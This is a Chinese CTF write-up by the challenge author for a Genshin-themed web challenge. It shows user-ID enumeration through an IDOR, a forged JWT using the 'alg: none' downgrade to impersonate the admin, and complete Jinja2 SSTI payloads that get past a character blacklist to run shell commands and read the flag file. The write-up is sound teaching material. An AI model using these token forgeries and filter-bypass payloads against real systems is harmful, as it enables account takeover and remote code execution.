# 天空岛的监测终端

众所周知，由于法大王如泥酣眠，天空岛现在监测机制非常人机，但我们的瓦学妹还是被做了局（女皇的智慧这块）

这一世，瓦学妹找到你，给了你一条连往天空岛的链路，你能够找到法大王藏在天空岛的线索吗？

> - Username: `ronova`
> - Password: `R0nOv@`

> 难度: Expert

> 出题人: Luminoria

## Writeup

这个题目写的 Expert，那自然是有 Expert 的道理，本题的考点包含了水平越权、JWT 签名降级、用户枚举、带黑名单的 SSTI

首先我们先按照题目要求登录网站，然后能看到我们来到的是瓦学妹的页面

![](./images/Snapzy_2026-12-02_10-31-24_032.png)

拉一下请求，可以看到请求比较少，但是可以看到有一个请求传了用户 ID

![](./images/Snapzy_2026-12-02_10-31-48_490.png)

其他请求基本上没什么价值，先看这个 API `/api/user/profile?userid=`，因为我们在页面上可以看到瓦学妹的 ID 是 40519，所以这里是可以合理猜测一下 ID 可能是按顺序排布的，或者说范围脱离不开纯数字的范畴，所以我们可以 fuzz 一下 ID 这个位置，看看能不能出什么结果，先设置范围从 1 到 99999 试试

于是能出来一堆数据，随便点一条发现是角色的信息，这里的返回数据的格式也跟瓦学妹的一样，说明这个地方是至少存在水平越权的

> 注：此处的 ID 每次启动会变，所以每个人是不一样的

![](./images/Snapzy_2026-12-02_10-40-54_793.png)

在这里面有一个很特别的条目是值得关注的，就是这里的数字长度是 4，而我们其他人的数字长度是 5，可以发现是法大王

![](./images/Snapzy_2026-12-02_10-41-45_653.png)

```json
{"code":200,"message":"ok","data":{"username":"phanes","email":"phanes@celestia.world","profile":{"nickname":"法涅斯","bio":"","role":"admin","location":"Celestia"}}}
```

而且可以看到法大王的 role 写的 `admin`，而其他人写的 `user`，所以这里我们要考虑如何变成法大王

在 Cookie 中可以看到鉴权使用的是 `token` 字段

```yaml
Cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJyb25vdmEiLCJ1aWQiOjQwNTE5LCJleHAiOjE3OTYyMjE4MTMsImlzcyI6Ikx1bWlub3JpYSJ9.bZBjyqhSnRCAjLMNipp9OlNqE_vt5r99kyK5UK0bwac
```

这个格式很明显就是 JWT，里面有 `sub` 和 `uid` 字段，对应了登录此系统的用户的信息

![](./images/Snapzy_2026-12-02_10-45-45_649.png)

这里的 `alg` 选的是 `HS256`，理论上我们应该尝试爆破对应的签名 `secret`，但是这里其实是爆不出来的，此处使用的 JWT 的 key 是通过 `os.urandom(32).hex()` 生成的，至少在比赛期间和 1 小时的容器时间来看，你是爆不出来的；同理，法大王的密码也是通过同样的方式处理的，所以这两条路是行不通的

这时候要考虑一条路叫 JWT 降级，JWT 是可以不写签名方法的，此时对应的签名头部分应该为

```json
{
  "alg": "none",
  "typ": "JWT"
}
```

也就是把 `HS256` 改成 `none`，然后把签名部分置空，由此可以修改一下，得到新的 token

`eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJwaGFuZXMiLCJ1aWQiOjY5NzAsImV4cCI6MTc5NjIyMTgxMywiaXNzIjoiTHVtaW5vcmlhIn0.`

更换后刷新，发现已经变成了法大王

![](./images/Snapzy_2026-12-02_10-54-32_033.png)

然后此时还出现了路由挂载功能，进入后发现我们可以在 `/page` 路由下挂载新的页面

一般来说页面元素可控可以考虑 SSTI 和 XSS，但是这里明显没有让法大王来访问的说法，所以应该是 SSTI

如何确定这里的引擎呢，可以通过 banner 来看，这里有 `server: uvicorn`，所以应该是 Python 类的，而 Python 类的常用的应该是 jinja2 引擎

![](./images/Snapzy_2026-12-02_11-30-24_078.png)

这里要怎么确认是否有 SSTI 呢，来一下经典 payload `{{7*7}}`，结果发现不给用

![](./images/Snapzy_2026-12-02_11-31-08_231.png)

没事，还有其他测试用的 payload，试试 `{% print url_for %}`（理论上这里可以用 `{% print 123 %}`，但是这里其实数字被 ban 了，fuzz 一下就能发现，所以用 `url_for` 来尝试）

发现能够正常出来，而且漏出鸡脚（jinja）了

![](./images/Snapzy_2026-12-02_11-58-11_840.png)

所以现在需要 fuzz 题目到底 ban 了什么，测出来应该是 ban 了

- `'`
- `"`
- `lipsum`
- `.`
- `[`
- `{{`
- `os`
- `__globals__`
- `__builtins__`
- `__import__`
- 所有数字
- `self`
- `first`
- `filter`
- `replace`
- `title`

因为这里 ban 了 `[`，所以这里获取数字不能用 `([g]|length)` 这种写法，要稍微麻烦一点，用 `dict(c=a)|join|count|string` 得到数字（前面这两种写法都应该得到数字 `1`）

这里试一下，写入 `{% set one=dict(c=a)|join|count|string %}{% print one %}`，添加一个页面，发现确实打印出了 1

![](./images/Snapzy_2026-12-02_16-36-02_064.png)

同理，用同样的 dict + join 方法可以构造出字符串，例如 `{% set pop=dict(po=a,p=b)|join %}`，从而得到 `pop` 字符串

所以现在我们的目标很明确，要先找到一个能够通过 SSTI 执行 RCE 的方式，这里我就直接给了，路径不唯一，你也可以按照你的思路去做

```jinja
{% set pop=dict(po=a,p=b)|join %}

{% set globals=dict(__globals=a,__=b)|join %}
{% set global_obj=url_for|attr(globals) %}

{% set builtins=dict(__builtins=a,__=b)|join %}
{% set builtins_obj=dict(global_obj)|attr(pop)(builtins) %}

{% set imp=dict(__imp=a,ort__=b)|join %}
{% set imp_obj=dict(builtins_obj)|attr(pop)(imp) %}

{% set o_s=dict(o=a,s=b)|join %}
{% set o_sobj=imp_obj(o_s) %}

{% set popen=dict(pop=a,en=b)|join %}
{% set popen_obj=o_sobj|attr(popen) %}
{% set read=dict(re=a,ad=b)|join %}

{% set chr=dict(ch=a,r=b)|join %}
{% set chr_obj=dict(builtins_obj)|attr(pop)(chr) %}

{% set nine=dict(ccccccccc=a)|join|count %}
{% set sep=dict(se=a,p=b)|join %}
{% set slash=o_sobj|attr(sep) %}
{% set space=(url_for|string|list)|attr(pop)(nine) %}

{% set ls=dict(l=a,s=b)|join %}

{% print popen_obj(ls~space~slash)|attr(read)() %}
```

看一下 `/` 下面有什么，你也可以用 `find` 什么的找，命令当然也是要自己构建一下了

![](./images/Snapzy_2026-12-02_17-29-53_368.png)

发现有个 `/f14g`，读出来

```jinja
{% set pop=dict(po=a,p=b)|join %}

{% set globals=dict(__globals=a,__=b)|join %}
{% set global_obj=url_for|attr(globals) %}

{% set builtins=dict(__builtins=a,__=b)|join %}
{% set builtins_obj=dict(global_obj)|attr(pop)(builtins) %}

{% set imp=dict(__imp=a,ort__=b)|join %}
{% set imp_obj=dict(builtins_obj)|attr(pop)(imp) %}

{% set o_s=dict(o=a,s=b)|join %}
{% set o_sobj=imp_obj(o_s) %}

{% set popen=dict(pop=a,en=b)|join %}
{% set popen_obj=o_sobj|attr(popen) %}
{% set read=dict(re=a,ad=b)|join %}

{% set chr=dict(ch=a,r=b)|join %}
{% set chr_obj=dict(builtins_obj)|attr(pop)(chr) %}

{% set nine=dict(ccccccccc=a)|join|count %}
{% set sep=dict(se=a,p=b)|join %}
{% set slash=o_sobj|attr(sep) %}
{% set space=(url_for|string|list)|attr(pop)(nine) %}

{% set one=dict(c=a)|join|count|string %}
{% set four=dict(cccc=a)|join|count|string %}
{% set cat=dict(ca=a,t=b)|join %}
{% set f=dict(f=a)|join %}
{% set g=dict(g=a)|join %}
{% set cmd=cat~space~slash~f~one~four~g %}

{% print popen_obj(cmd)|attr(read)() %}
```

然后就出来了

![](./images/Snapzy_2026-12-02_17-38-08_486.png)

## 后记

我的瓦学妹什么时候才能进池子（哭

![](./images/20261202173904_485_4.jpg)

